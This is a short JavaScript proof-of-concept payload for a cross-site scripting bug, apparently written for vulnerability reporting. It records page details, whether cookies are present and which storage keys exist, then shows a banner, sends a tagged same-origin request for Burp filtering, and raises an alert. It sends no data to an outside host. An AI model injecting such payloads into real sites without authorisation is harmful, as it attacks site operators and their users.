(function () {
  try {
    var proof = 'XSS PoC\n'
      + 'origin   : ' + location.origin + '\n'
      + 'href     : ' + location.href + '\n'
      + 'cookie   : ' + (document.cookie ? 'present (' + document.cookie.length + ' chars)' : 'none') + '\n'
      + 'localStorage keys: ' + JSON.stringify(Object.keys(localStorage));

    window.__USRC_POC_EXECUTED = {
      origin: location.origin,
      href: location.href,
      cookiePresent: document.cookie.length > 0,
      localStorageKeys: Object.keys(localStorage)
    };

    document.title = 'USRC-POC-EXECUTED';
    var d = document.createElement('div');
    d.id = 'usrc-poc-banner';
    d.setAttribute('style', 'position:fixed;top:0;left:0;right:0;z-index:2147483647;'
      + 'background:#b91c1c;color:#fff;font:14px/1.6 Consolas,monospace;padding:12px 16px;'
      + 'white-space:pre-wrap;word-break:break-all');
    d.textContent = '[USRC PoC] ' + proof;
    if (document.body) document.body.appendChild(d);

    // 只读回显: 便于在 Burp 历史里按 X-UeBi-Test: usrc-recon-xss-exec 过滤定位
    try {
      fetch('/accounts/settings', {
        method: 'GET',
        credentials: 'omit',
        cache: 'no-store',
        headers: { 'X-UeBi-Test': 'usrc-recon-xss-exec' }
      }).then(function (r) {
        window.__USRC_POC_BEACON = 'HTTP ' + r.status;
      }).catch(function (e) {
        window.__USRC_POC_BEACON = 'ERR ' + e;
      });
    } catch (e) {}

    // 弹窗放在最后: alert 会阻塞后续脚本执行
    alert(proof);
  } catch (e) {
    try { alert('USRC PoC error: ' + e); } catch (_) {}
  }
})();
